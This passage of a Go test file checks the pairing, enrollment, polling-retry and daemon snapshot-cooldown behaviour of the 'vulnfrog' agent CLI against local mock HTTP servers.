		t.Errorf("invalid env exit = %d stderr = %q, want exit 2 and invalid --workspace", code, stderr)
	}

	t.Setenv("VULNFROG_WORKSPACE", "ws_env")
	code, _, stderr = captureCLIOutput(t, func() int {
		return runCLI([]string{"pair", "--workspace", ""})
	})
	if code != 2 || !strings.Contains(stderr, "--workspace must not be empty") {
		t.Errorf("empty explicit workspace exit = %d stderr = %q, want exit 2 and --workspace must not be empty", code, stderr)
	}
}

func TestPairPollUnexpectedStatusIsError(t *testing.T) {
	t.Parallel()
	srv, requests := captureServer(t, http.StatusInternalServerError, map[string]string{"error": "boom"})
	client := NewClient(srv.URL, "", false)

	resp, status, err := client.PairPoll(context.Background(), PairPollRequest{PairingID: "pair-1", PollSecret: "secret"})
	if err == nil {
		t.Fatalf("PairPoll() error = nil, want failure (resp %+v, status %d)", resp, status)
	}
	var statusErr *apiStatusError
	if !errors.As(err, &statusErr) || statusErr.StatusCode != http.StatusInternalServerError {
		t.Fatalf("error = %v, want *apiStatusError with status 500", err)
	}
	captured := <-requests
	if captured.path != pairPollPath {
		t.Errorf("path = %s, want %s", captured.path, pairPollPath)
	}
	if auth := captured.header.Get("Authorization"); auth != "" {
		t.Errorf("Authorization = %q, want empty", auth)
	}
}

func TestPairCommandRejectsNonPositiveTimeout(t *testing.T) {
	code, _, stderr := captureCLIOutput(t, func() int {
		return runCLI([]string{"pair", "--timeout", "0"})
	})
	if code != 2 {
		t.Fatalf("exit = %d, want 2 (stderr: %s)", code, stderr)
	}
	if !strings.Contains(stderr, "--timeout must be greater than zero") {
		t.Errorf("stderr = %q, want timeout validation message", stderr)
	}
}

func TestPairCommandRetriesTransientPollError(t *testing.T) {
	stubPairPollSleep(t)

	var polls int32
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case pairStartPath:
			_ = json.NewEncoder(w).Encode(PairStartResponse{
				PairingID:       "pair-1",
				PairingCode:     "PAIR-1234",
				PollSecret:      "poll-secret",
				ExpiresAt:       time.Now().Add(time.Minute),
				IntervalSeconds: 1,
			})
		case pairPollPath:
			if atomic.AddInt32(&polls, 1) == 1 {
				w.WriteHeader(http.StatusServiceUnavailable)
				_ = json.NewEncoder(w).Encode(map[string]string{"error": "boom"})
				return
			}
			_ = json.NewEncoder(w).Encode(PairPollResponse{
				Status:      "approved",
				HostID:      "host-1",
				WorkspaceID: "ws-1",
				AgentToken:  "paired-token",
			})
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer srv.Close()

	stateFile := filepath.Join(t.TempDir(), "agent.token")
	code, stdout, stderr := captureCLIOutput(t, func() int {
		return runCLI([]string{"pair", "--server", srv.URL, "--state-file", stateFile})
	})
	if code != 0 {
		t.Fatalf("exit = %d, want 0 (stderr: %s)", code, stderr)
	}
	if !strings.Contains(stderr, "transient poll error") {
		t.Errorf("stderr = %q, want transient poll warning", stderr)
	}
	if !strings.Contains(stdout, "Paired host host-1 in workspace ws-1") {
		t.Errorf("stdout = %q, want approval message", stdout)
	}
	if got := atomic.LoadInt32(&polls); got != 2 {
		t.Errorf("poll calls = %d, want 2", got)
	}
	token, err := loadAgentToken(stateFile)
	if err != nil {
		t.Fatalf("loadAgentToken() error = %v", err)
	}
	if token != "paired-token" {
		t.Errorf("saved token = %q, want paired-token", token)
	}
}

func TestPairCommandNonBlocking(t *testing.T) {
	cases := []struct {
		name string
		flag string
	}{
		{name: "non-blocking", flag: "--non-blocking"},
		{name: "background", flag: "--background"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			var polls int32
			var mu sync.Mutex
			var startReq PairStartRequest
			expires := time.Date(2026, 12, 7, 12, 0, 0, 0, time.UTC)
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Type", "application/json")
				switch r.URL.Path {
				case pairStartPath:
					var req PairStartRequest
					_ = json.NewDecoder(r.Body).Decode(&req)
					mu.Lock()
					startReq = req
					mu.Unlock()
					_ = json.NewEncoder(w).Encode(PairStartResponse{
						PairingID:       "pair-1",
						PairingCode:     "PAIR-5678",
						PollSecret:      "poll-secret",
						ExpiresAt:       expires,
						IntervalSeconds: 7,
					})
				case pairPollPath:
					atomic.AddInt32(&polls, 1)
					_ = json.NewEncoder(w).Encode(PairPollResponse{Status: "pending"})
				default:
					w.WriteHeader(http.StatusNotFound)
				}
			}))
			defer srv.Close()

			stateFile := filepath.Join(t.TempDir(), "agent.token")
			code, stdout, stderr := captureCLIOutput(t, func() int {
				return runCLI([]string{"pair", "--server", srv.URL, "--state-file", stateFile, tc.flag, "--tag", "env=prod"})
			})
			if code != 0 {
				t.Fatalf("exit = %d, want 0 (stderr: %s)", code, stderr)
			}
			for _, want := range []string{
				"Pairing code: PAIR-5678",
				"Approve on server: vulnfrog enroll approve PAIR-5678",
				"vulnfrog-agent run",
			} {
				if !strings.Contains(stdout, want) {
					t.Errorf("stdout missing %q:\n%s", want, stdout)
				}
			}
			if strings.Contains(stdout, "<workspace>") {
				t.Errorf("stdout = %q, want no <workspace> placeholder", stdout)
			}
			if got := atomic.LoadInt32(&polls); got != 0 {
				t.Errorf("poll calls = %d, want 0", got)
			}
			if _, err := os.Stat(stateFile); !errors.Is(err, os.ErrNotExist) {
				t.Errorf("state file err = %v, want not-exist", err)
			}

			pendingPath := pendingPairingPath(stateFile)
			info, err := os.Stat(pendingPath)
			if err != nil {
				t.Fatalf("stat pending file: %v", err)
			}
			if perm := info.Mode().Perm(); perm != 0o600 {
				t.Errorf("pending file mode = %o, want 600", perm)
			}
			pending, err := loadPendingPairing(pendingPath)
			if err != nil {
				t.Fatalf("loadPendingPairing() error = %v", err)
			}
			if pending == nil {
				t.Fatal("pending pairing = nil, want saved state")
			}
			if pending.PairingID != "pair-1" || pending.PairingCode != "PAIR-5678" || pending.PollSecret != "poll-secret" {
				t.Errorf("pending = %+v, want pairing id/code/secret", pending)
			}
			if pending.ServerURL != srv.URL {
				t.Errorf("pending server url = %q, want %q", pending.ServerURL, srv.URL)
			}
			if pending.IntervalSeconds != 7 {
				t.Errorf("pending interval = %d, want 7", pending.IntervalSeconds)
			}
			if !pending.ExpiresAt.Equal(expires) {
				t.Errorf("pending expires = %v, want %v", pending.ExpiresAt, expires)
			}
			if pending.Tags["env"] != "prod" {
				t.Errorf("pending tags = %v, want env=prod", pending.Tags)
			}
			mu.Lock()
			gotStart := startReq
			mu.Unlock()
			if gotStart.Tags["env"] != "prod" {
				t.Errorf("pair start tags = %v, want env=prod", gotStart.Tags)
			}
		})
	}
}

func TestPairCommandNonBlockingRequiresStateFile(t *testing.T) {
	code, _, stderr := captureCLIOutput(t, func() int {
		return runCLI([]string{"pair", "--non-blocking", "--state-file", ""})
	})
	if code != 2 {
		t.Fatalf("exit = %d, want 2 (stderr: %s)", code, stderr)
	}
	if !strings.Contains(stderr, "--state-file") {
		t.Errorf("stderr = %q, want --state-file requirement", stderr)
	}
}

func TestResolveAgentTokenCompletesPendingPairing(t *testing.T) {
	stubPairPollSleep(t)

	var polls int32
	var mu sync.Mutex
	var pollReqs []PairPollRequest
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		if r.URL.Path != pairPollPath {
			w.WriteHeader(http.StatusNotFound)
			return
		}
		var req PairPollRequest
		_ = json.NewDecoder(r.Body).Decode(&req)
		mu.Lock()
		pollReqs = append(pollReqs, req)
		mu.Unlock()
		if atomic.AddInt32(&polls, 1) == 1 {
			w.WriteHeader(http.StatusAccepted)
			_ = json.NewEncoder(w).Encode(PairPollResponse{Status: "pending", IntervalSeconds: 1})
			return
		}
		_ = json.NewEncoder(w).Encode(PairPollResponse{Status: "approved", AgentToken: "vfa_paired_token"})
	}))
	defer srv.Close()

	stateFile := filepath.Join(t.TempDir(), "agent.token")
	pendingPath := pendingPairingPath(stateFile)
	if err := savePendingPairing(pendingPath, PendingPairing{
		PairingID:       "pair-1",
		PairingCode:     "PAIR-9999",
		PollSecret:      "poll-secret",
		ServerURL:       srv.URL,
		Tags:            map[string]string{"env": "prod"},
		IntervalSeconds: 1,
	}); err != nil {
		t.Fatalf("savePendingPairing() error = %v", err)
	}

	cfg := config.AgentConfig{}
	if err := resolveAgentToken(context.Background(), &cfg, stateFile); err != nil {
		t.Fatalf("resolveAgentToken() error = %v", err)
	}
	if cfg.AgentToken != "vfa_paired_token" {
		t.Errorf("cfg.AgentToken = %q, want vfa_paired_token", cfg.AgentToken)
	}
	if cfg.ServerURL != srv.URL {
		t.Errorf("cfg.ServerURL = %q, want %q", cfg.ServerURL, srv.URL)
	}
	if cfg.Tags["env"] != "prod" {
		t.Errorf("cfg.Tags = %v, want env=prod", cfg.Tags)
	}
	assertSavedToken(t, stateFile, "vfa_paired_token")
	if _, err := os.Stat(pendingPath); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("pending file err = %v, want not-exist", err)
	}
	if got := atomic.LoadInt32(&polls); got != 2 {
		t.Errorf("poll calls = %d, want 2", got)
	}
	mu.Lock()
	gotPolls := append([]PairPollRequest(nil), pollReqs...)
	mu.Unlock()
	for _, poll := range gotPolls {
		if poll.PairingID != "pair-1" || poll.PollSecret != "poll-secret" {
			t.Errorf("poll request = %+v, want pairing id and secret", poll)
		}
	}
}

func TestPairPollHonorsRetryAfter(t *testing.T) {
	setup := func(t *testing.T, handler http.HandlerFunc) (*httptest.Server, *[]time.Duration) {
		t.Helper()
		origSleep, origJitter := pairPollSleep, retryJitterUnitFn
		var sleeps []time.Duration
		pairPollSleep = func(_ context.Context, d time.Duration) error {
			sleeps = append(sleeps, d)
			return nil
		}
		retryJitterUnitFn = func() float64 { return 0 }
		t.Cleanup(func() {
			pairPollSleep, retryJitterUnitFn = origSleep, origJitter
		})
		srv := httptest.NewServer(handler)
		t.Cleanup(srv.Close)
		return srv, &sleeps
	}
	pollWith429ThenApproved := func(w http.ResponseWriter, r *http.Request, polls *int32, startHeaders PairStartResponse) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case pairStartPath:
			_ = json.NewEncoder(w).Encode(startHeaders)
		case pairPollPath:
			if atomic.AddInt32(polls, 1) == 1 {
				w.Header().Set("Retry-After", "12")
				w.WriteHeader(http.StatusTooManyRequests)
				_ = json.NewEncoder(w).Encode(map[string]string{"error": "slow down"})
				return
			}
			_ = json.NewEncoder(w).Encode(PairPollResponse{
				Status:      "approved",
				HostID:      "host-1",
				WorkspaceID: "ws-1",
				AgentToken:  "vfa_paired_token",
			})
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}

	t.Run("cmdPair", func(t *testing.T) {
		var polls int32
		srv, sleeps := setup(t, func(w http.ResponseWriter, r *http.Request) {
			pollWith429ThenApproved(w, r, &polls, PairStartResponse{
				PairingID:       "pair-1",
				PairingCode:     "PAIR-1234",
				PollSecret:      "poll-secret",
				ExpiresAt:       time.Now().Add(time.Minute),
				IntervalSeconds: 1,
			})
		})
		stateFile := filepath.Join(t.TempDir(), "agent.token")
		code, _, stderr := captureCLIOutput(t, func() int {
			return runCLI([]string{"pair", "--server", srv.URL, "--state-file", stateFile})
		})
		if code != 0 {
			t.Fatalf("exit = %d, want 0 (stderr: %s)", code, stderr)
		}
		if !strings.Contains(stderr, "transient poll error") {
			t.Errorf("stderr = %q, want transient poll warning", stderr)
		}
		assertSavedToken(t, stateFile, "vfa_paired_token")
		if len(*sleeps) != 1 || (*sleeps)[0] != 12*time.Second {
			t.Fatalf("sleeps = %v, want [12s]", *sleeps)
		}
	})

	t.Run("completePendingPairing", func(t *testing.T) {
		var polls int32
		srv, sleeps := setup(t, func(w http.ResponseWriter, r *http.Request) {
			pollWith429ThenApproved(w, r, &polls, PairStartResponse{})
		})
		stateFile := filepath.Join(t.TempDir(), "agent.token")
		pendingPath := pendingPairingPath(stateFile)
		if err := savePendingPairing(pendingPath, PendingPairing{
			PairingID:       "pair-1",
			PairingCode:     "PAIR-9999",
			PollSecret:      "poll-secret",
			ServerURL:       srv.URL,
			IntervalSeconds: 5,
		}); err != nil {
			t.Fatalf("savePendingPairing() error = %v", err)
		}
		cfg := config.AgentConfig{}
		if err := resolveAgentToken(context.Background(), &cfg, stateFile); err != nil {
			t.Fatalf("resolveAgentToken() error = %v", err)
		}
		if cfg.AgentToken != "vfa_paired_token" {
			t.Errorf("cfg.AgentToken = %q, want vfa_paired_token", cfg.AgentToken)
		}
		assertSavedToken(t, stateFile, "vfa_paired_token")
		if len(*sleeps) != 1 || (*sleeps)[0] != 12*time.Second {
			t.Fatalf("sleeps = %v, want [12s]", *sleeps)
		}
	})

	t.Run("transient 503 preserves poll interval floor", func(t *testing.T) {
		var polls int32
		srv, sleeps := setup(t, func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			switch r.URL.Path {
			case pairStartPath:
				_ = json.NewEncoder(w).Encode(PairStartResponse{
					PairingID:       "pair-2",
					PairingCode:     "PAIR-5678",
					PollSecret:      "poll-secret",
					ExpiresAt:       time.Now().Add(time.Minute),
					IntervalSeconds: 5,
				})
			case pairPollPath:
				if atomic.AddInt32(&polls, 1) == 1 {
					w.WriteHeader(http.StatusServiceUnavailable)
					return
				}
				_ = json.NewEncoder(w).Encode(PairPollResponse{
					Status:      "approved",
					HostID:      "host-1",
					WorkspaceID: "ws-1",
					AgentToken:  "vfa_paired_token",
				})
			default:
				w.WriteHeader(http.StatusNotFound)
			}
		})
		stateFile := filepath.Join(t.TempDir(), "agent.token")
		code, _, stderr := captureCLIOutput(t, func() int {
			return runCLI([]string{"pair", "--server", srv.URL, "--state-file", stateFile})
		})
		if code != 0 {
			t.Fatalf("exit = %d, want 0 (stderr: %s)", code, stderr)
		}
		if len(*sleeps) != 1 || (*sleeps)[0] != 5*time.Second {
			t.Fatalf("sleeps = %v, want [5s] (must not accelerate below poll interval)", *sleeps)
		}
	})
}

func TestDaemonRetryAfterCooldownSuppressesImmediateResubmit(t *testing.T) {
	origCollect, origSleep, origJitter, origID := collectFactsFn, retrySleepFn, retryJitterUnitFn, scheduleIdentityFn
	t.Cleanup(func() {
		collectFactsFn, retrySleepFn, retryJitterUnitFn, scheduleIdentityFn = origCollect, origSleep, origJitter, origID
	})
	retrySleepFn = func(context.Context, time.Duration) error { return nil }
	retryJitterUnitFn = func() float64 { return 0 }
	scheduleIdentityFn = func(config.AgentConfig) string { return "" }
	collectFactsFn = func(ctx context.Context, cfg config.AgentConfig, mode string, sensor *ebpf.Sensor) models.SnapshotFacts {
		return models.SnapshotFacts{SnapshotMode: mode, Host: models.HostMetadata{Hostname: "cool-1"}}
	}

	synctest.Test(t, func(t *testing.T) {
		var snapCalls atomic.Int32
		client := inMemoryAgentClient(func(w http.ResponseWriter, r *http.Request) {
			w.Header().Set("Content-Type", "application/json")
			switch r.URL.Path {
			case snapshotPath:
				if snapCalls.Add(1) <= 3 {
					w.Header().Set("Retry-After", "15")
					w.WriteHeader(http.StatusTooManyRequests)
					_, _ = w.Write([]byte(`{"error":"busy"}`))
					return
				}
				_ = json.NewEncoder(w).Encode(SnapshotResponse{SnapshotID: "snap_ok", PostureScore: 100})
			case "/api/v1/ingest/heartbeat":
				_ = json.NewEncoder(w).Encode(HeartbeatResponse{OK: true})
			default:
				http.NotFound(w, r)
			}
		})
		ctx, cancel := context.WithCancel(context.Background())
		defer cancel()
		cfg := config.DefaultAgentConfig()
		cfg.ServerURL = client.ServerURL
		cfg.AgentToken = client.Token
		cfg.Interval = time.Second
		cfg.InventoryInterval = time.Hour
		cfg.Heartbeat = time.Hour
		cfg.LogsEnabled = false
		cfg.EBPFEnabled = false
		go runDaemonWithTrigger(ctx, cfg, client, ebpf.NewSensor(ebpf.SensorOptions{}), make(chan os.Signal, 1))
		synctest.Wait()
		if got := snapCalls.Load(); got != 3 {
			t.Fatalf("initial snapCalls = %d, want 3", got)
		}
		<-time.After(15*time.Second - time.Nanosecond)
		synctest.Wait()
		if got := snapCalls.Load(); got != 3 {
			t.Fatalf("snapCalls during Retry-After cooldown = %d, want 3", got)
		}
		<-time.After(time.Nanosecond)
		synctest.Wait()
		if got := snapCalls.Load(); got != 4 {
			t.Fatalf("snapCalls at cooldown expiry = %d, want 4", got)
		}
	})
}

func TestDaemonHeartbeatEpochNoImmediateScanAndAbortsSupersededRetry(t *testing.T) {
	origCollect, origSleep, origJitter, origNow, origID := collectFactsFn, retrySleepFn, retryJitterUnitFn, agentNowFn, scheduleIdentityFn
	t.Cleanup(func() {
		collectFactsFn, retrySleepFn, retryJitterUnitFn, agentNowFn, scheduleIdentityFn = origCollect, origSleep, origJitter, origNow, origID
	})

	fakeNow := time.Date(2026, 12, 23, 12, 0, 0, 0, time.UTC)
	agentNowFn = func() time.Time { return fakeNow }
	retryJitterUnitFn = func() float64 { return 0 }
	scheduleIdentityFn = func(config.AgentConfig) string { return "" }

	sleepEntered := make(chan time.Duration, 4)
	sleepCanceled := make(chan struct{}, 4)
	retrySleepFn = func(ctx context.Context, d time.Duration) error {
		select {
		case sleepEntered <- d:
		default:
		}
		<-ctx.Done()
		select {
		case sleepCanceled <- struct{}{}:
		default:
		}
		return ctx.Err()
	}

	var hbEpochACount, hbEpochBCount atomic.Int32
	hbEpochAReady := make(chan struct{}, 1)
	hbEpochBReady := make(chan struct{}, 1)
	hbEpochAQuiet := make(chan struct{}, 1)
	hbEpochBQuiet := make(chan struct{}, 1)
	var servedEpoch atomic.Value
	servedEpoch.Store("")
	collectFactsFn = func(ctx context.Context, cfg config.AgentConfig, mode string, sensor *ebpf.Sensor) models.SnapshotFacts {
		return models.SnapshotFacts{SnapshotMode: mode, Host: models.HostMetadata{Hostname: "superseded-host"}}
	}

	var epochACalls, epochBCalls atomic.Int32
	initialDone := make(chan struct{}, 1)
	epochBDone := make(chan SnapshotRequest, 4)
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.Header().Set("Content-Type", "application/json")
		switch r.URL.Path {
		case "/api/v1/ingest/heartbeat":
			ep := servedEpoch.Load().(string)
			_ = json.NewEncoder(w).Encode(HeartbeatResponse{OK: true, EvidenceEpoch: ep})
			switch ep {
			case "epoch-a":
				// Second heartbeat for epoch-a guarantees the first response's epochs.set completed.
				n := hbEpochACount.Add(1)
				if n == 2 {
					select {
					case hbEpochAReady <- struct{}{}:
					default:
					}
				}
				if n == 5 {
					select {
					case hbEpochAQuiet <- struct{}{}:
					default:
					}
				}
			case "epoch-b":
				n := hbEpochBCount.Add(1)
				if n == 2 {
					select {
					case hbEpochBReady <- struct{}{}:
					default:
					}
				}
				if n == 5 {
					select {
					case hbEpochBQuiet <- struct{}{}:
					default:
					}
				}
			}
		case snapshotPath:
			zr, err := gzip.NewReader(r.Body)
			if err != nil {
				w.WriteHeader(http.StatusBadRequest)
				return
			}
			raw, _ := io.ReadAll(zr)
			_ = zr.Close()
			var req SnapshotRequest
			_ = json.Unmarshal(raw, &req)
			switch req.Facts.EvidenceEpoch {
			case "":
				_ = json.NewEncoder(w).Encode(SnapshotResponse{SnapshotID: "snap_init", PostureScore: 100})
				select {
				case initialDone <- struct{}{}:
				default:
				}
			case "epoch-a":
				epochACalls.Add(1)
				w.Header().Set("Retry-After", "60")
				w.WriteHeader(http.StatusServiceUnavailable)
			case "epoch-b":
				epochBCalls.Add(1)
				_ = json.NewEncoder(w).Encode(SnapshotResponse{SnapshotID: "snap_eb", PostureScore: 100})
				select {
				case epochBDone <- req:
				default:
				}
			default:
				w.WriteHeader(http.StatusBadRequest)
			}
		default:
			http.NotFound(w, r)
		}
	}))
	defer srv.Close()

	ctx, cancel := context.WithCancel(context.Background())
	cfg := config.DefaultAgentConfig()
	cfg.ServerURL = srv.URL
	cfg.AgentToken = "agent-tok"
	cfg.Interval = time.Hour
	cfg.InventoryInterval = time.Hour
	cfg.Heartbeat = 20 * time.Millisecond
	cfg.LogsEnabled = false
	cfg.EBPFEnabled = false

	reload := make(chan os.Signal, 1)
	done := make(chan int, 1)
	go func() {
		done <- runDaemonWithTrigger(ctx, cfg, NewClient(srv.URL, "agent-tok", false), ebpf.NewSensor(ebpf.SensorOptions{}), reload)
	}()
	defer func() {
		cancel()
		<-done
	}()

	select {
	case <-initialDone:
	case <-time.After(2 * time.Second):
		t.Fatal("initial snapshot did not complete")
	}

	// (a) Heartbeat returning epoch-a must NOT trigger a scan on its own.
	servedEpoch.Store("epoch-a")
	select {
	case <-hbEpochAReady:
	case <-time.After(2 * time.Second):
		t.Fatal("heartbeat did not store epoch-a")
	}
	select {
	case <-hbEpochAQuiet:
	case <-time.After(2 * time.Second):
		t.Fatal("heartbeat did not complete additional epoch-a cycles")
	}
	if got := epochACalls.Load(); got != 0 {
		t.Fatalf("epoch-a attempts before local trigger = %d, want 0 (heartbeat must not trigger scan)", got)
	}

	// (b) Locally triggered scan for epoch-a hits 503 Retry-After: 60 and enters retry sleep.
	reload <- os.Interrupt
	select {
	case d := <-sleepEntered:
		if d != 60*time.Second {
			t.Fatalf("retry sleep = %s, want 60s", d)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("epoch-a did not enter retry backoff sleep")
	}

	// Advancing the stored epoch to epoch-b aborts stale epoch-a retries immediately.
	servedEpoch.Store("epoch-b")
	select {
	case <-sleepCanceled:
	case <-time.After(2 * time.Second):
		t.Fatal("stale epoch-a retry sleep was not canceled when epoch advanced to epoch-b")
	}
	select {
	case <-hbEpochBReady:
	case <-time.After(2 * time.Second):
		t.Fatal("heartbeat did not store epoch-b")
	}

	select {
	case <-hbEpochBQuiet:
	case <-time.After(2 * time.Second):
		t.Fatal("heartbeat did not complete additional epoch-b cycles")
	}
	if got := epochACalls.Load(); got != 1 {
		t.Fatalf("epoch-a attempts = %d, want 1 (superseded retries must abort early)", got)
	}
	if got := epochBCalls.Load(); got != 0 {
		t.Fatalf("epoch-b attempts before local trigger = %d, want 0 (heartbeat must not trigger scan)", got)
	}

	// Next local trigger collects and uploads fresh epoch-b in full mode.
	reload <- os.Interrupt
	select {
	case req := <-epochBDone:
		if req.SnapshotMode != models.SnapshotModeFull {
			t.Fatalf("epoch-b snapshot mode = %q, want full", req.SnapshotMode)
		}
	case <-time.After(2 * time.Second):
		t.Fatal("locally triggered scan did not upload fresh epoch-b")
	}
}

func TestResolveAgentTokenPendingPairingRejectedAndExpired(t *testing.T) {
	stubPairPollSleep(t)

	cases := []struct {
		name       string
		statusCode int
		resp       PairPollResponse
		wantErr    string
	}{
		{
			name:       "rejected",
			statusCode: http.StatusForbidden,
			resp:       PairPollResponse{Status: "rejected", Error: "approval denied"},
			wantErr:    "pairing rejected: approval denied",
		},
		{
			name:       "expired",
			statusCode: http.StatusGone,
			resp:       PairPollResponse{Status: "expired"},
			wantErr:    "pairing expired",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Type", "application/json")
				if r.URL.Path != pairPollPath {
					w.WriteHeader(http.StatusNotFound)
					return
				}
				w.WriteHeader(tc.statusCode)
				_ = json.NewEncoder(w).Encode(tc.resp)
			}))
			defer srv.Close()

			stateFile := filepath.Join(t.TempDir(), "agent.token")
			pendingPath := pendingPairingPath(stateFile)
			if err := savePendingPairing(pendingPath, PendingPairing{
				PairingID:   "pair-1",
				PairingCode: "PAIR-9999",
				PollSecret:  "poll-secret",
				ServerURL:   srv.URL,
			}); err != nil {
				t.Fatalf("savePendingPairing() error = %v", err)
			}

			cfg := config.AgentConfig{}
			err := resolveAgentToken(context.Background(), &cfg, stateFile)
			if err == nil {
				t.Fatal("resolveAgentToken() error = nil, want failure")
			}
			if !strings.Contains(err.Error(), tc.wantErr) {
				t.Errorf("error = %q, want %q", err, tc.wantErr)
			}
			if cfg.AgentToken != "" {
				t.Errorf("cfg.AgentToken = %q, want empty", cfg.AgentToken)
			}
			if _, statErr := os.Stat(pendingPath); !errors.Is(statErr, os.ErrNotExist) {
				t.Errorf("pending file err = %v, want not-exist", statErr)
			}
			if _, statErr := os.Stat(stateFile); !errors.Is(statErr, os.ErrNotExist) {
				t.Errorf("state file err = %v, want not-exist", statErr)
			}
		})
	}
}

func TestResolveAgentTokenClearsStalePendingWhenTokenExists(t *testing.T) {
	t.Parallel()
	stateFile := filepath.Join(t.TempDir(), "agent.token")
	if err := saveAgentToken(stateFile, "vfa_existing"); err != nil {
		t.Fatalf("saveAgentToken() error = %v", err)
	}
	pendingPath := pendingPairingPath(stateFile)
	if err := savePendingPairing(pendingPath, PendingPairing{PairingID: "pair-1", PollSecret: "secret"}); err != nil {
		t.Fatalf("savePendingPairing() error = %v", err)
	}

	cfg := config.AgentConfig{}
	if err := resolveAgentToken(context.Background(), &cfg, stateFile); err != nil {
		t.Fatalf("resolveAgentToken() error = %v", err)
	}
	if cfg.AgentToken != "vfa_existing" {
		t.Errorf("cfg.AgentToken = %q, want vfa_existing", cfg.AgentToken)
	}
	if _, err := os.Stat(pendingPath); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("pending file err = %v, want not-exist", err)
	}
}

func TestIsRetryableStatusCodes(t *testing.T) {
	t.Parallel()
	cases := map[int]bool{
		http.StatusMovedPermanently:    false,
		http.StatusNotModified:         false,
		http.StatusBadRequest:          false,
		http.StatusUnauthorized:        false,
		http.StatusNotFound:            false,
		http.StatusRequestTimeout:      true,
		http.StatusTooManyRequests:     true,
		http.StatusInternalServerError: true,
		http.StatusServiceUnavailable:  true,
		http.StatusBadGateway:          true,
	}
	for status, want := range cases {
		err := &apiStatusError{StatusCode: status}
		if got := isRetryable(err); got != want {
			t.Errorf("isRetryable(%d) = %v, want %v", status, got, want)
		}
	}
	if !isRetryable(errors.New("network down")) {
		t.Error("isRetryable(network error) = false, want true")
	}
}

func TestPairCommandRejectedAndExpired(t *testing.T) {
	stubPairPollSleep(t)

	cases := []struct {
		name       string
		statusCode int
		resp       PairPollResponse
		wantErr    string
	}{
		{
			name:       "rejected",
			statusCode: http.StatusForbidden,
			resp:       PairPollResponse{Status: "rejected", Error: "approval denied"},
			wantErr:    "pairing rejected: approval denied",
		},
		{
			name:       "expired",
			statusCode: http.StatusGone,
			resp:       PairPollResponse{Status: "expired"},
			wantErr:    "pairing expired",
		},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
				w.Header().Set("Content-Type", "application/json")
				switch r.URL.Path {
				case pairStartPath:
					_ = json.NewEncoder(w).Encode(PairStartResponse{
						PairingID:   "pair-1",
						PairingCode: "PAIR-1234",
						PollSecret:  "poll-secret",
						ExpiresAt:   time.Now().Add(time.Minute),
					})
				case pairPollPath:
					w.WriteHeader(tc.statusCode)
					_ = json.NewEncoder(w).Encode(tc.resp)
				default:
					w.WriteHeader(http.StatusNotFound)
				}
			}))
			defer srv.Close()

			stateFile := filepath.Join(t.TempDir(), "agent.token")
			code, _, stderr := captureCLIOutput(t, func() int {
				return runCLI([]string{"pair", "--server", srv.URL, "--state-file", stateFile})
			})
			if code != 1 {
				t.Fatalf("exit = %d, want 1 (stderr: %s)", code, stderr)
			}
			if !strings.Contains(stderr, tc.wantErr) {
				t.Errorf("stderr = %q, want %q", stderr, tc.wantErr)
			}
			if _, err := os.Stat(stateFile); !errors.Is(err, os.ErrNotExist) {
				t.Errorf("state file err = %v, want not-exist", err)
			}
		})
	}
}

func TestEnrollCommandFromEnvToken(t *testing.T) {
	t.Setenv("VULNFROG_ENROLL_TOKEN", "env-token")
	want := EnrollResponse{HostID: "host-1", AgentToken: "agent-token-1", WorkspaceID: "ws-1"}
	srv, requests := captureServer(t, http.StatusOK, want)
	stateFile := filepath.Join(t.TempDir(), "agent.token")

	code, stdout, stderr := captureCLIOutput(t, func() int {
		return runCLI([]string{"enroll", "--server", srv.URL, "--state-file", stateFile, "--tag", "env=prod", "--tag", "pci"})
	})
	if code != 0 {
		t.Fatalf("exit = %d, want 0 (stderr: %s)", code, stderr)
	}
	if !strings.Contains(stdout, "Enrolled host host-1 in workspace ws-1") {
		t.Errorf("stdout = %q", stdout)
	}
	if strings.Contains(stderr, "--enroll") {
		t.Errorf("stderr = %q, want no --enroll warning", stderr)
	}
	assertSavedToken(t, stateFile, "agent-token-1")

	captured := <-requests
	var sent EnrollRequest
	if err := json.Unmarshal(captured.body, &sent); err != nil {
		t.Fatalf("decode enroll request: %v", err)
	}
	if sent.EnrollmentToken != "env-token" {
		t.Errorf("enrollment token = %q, want env-token", sent.EnrollmentToken)
	}
	if want := map[string]string{"env": "prod", "pci": ""}; !reflect.DeepEqual(sent.Tags, want) {
		t.Errorf("enroll tags = %v, want %v", sent.Tags, want)
	}
	if auth := captured.header.Get("Authorization"); auth != "" {
		t.Errorf("Authorization = %q, want empty", auth)
	}
}

func TestEnrollCommandFromStdin(t *testing.T) {
	want := EnrollResponse{HostID: "host-1", AgentToken: "stdin-token-1", WorkspaceID: "ws-1"}
	srv, requests := captureServer(t, http.StatusOK, want)
	stateFile := filepath.Join(t.TempDir(), "agent.token")
	withStdin(t, "  stdin-secret \n")

	code, stdout, stderr := captureCLIOutput(t, func() int {
		return runCLI([]string{"enroll", "--server", srv.URL, "--enroll-stdin", "--state-file", stateFile})
	})
	if code != 0 {
		t.Fatalf("exit = %d, want 0 (stderr: %s)", code, stderr)
	}
	if !strings.Contains(stdout, "Enrolled host host-1 in workspace ws-1") {
		t.Errorf("stdout = %q", stdout)
	}
	if strings.Contains(stderr, "--enroll") {
		t.Errorf("stderr = %q, want no --enroll warning", stderr)
	}
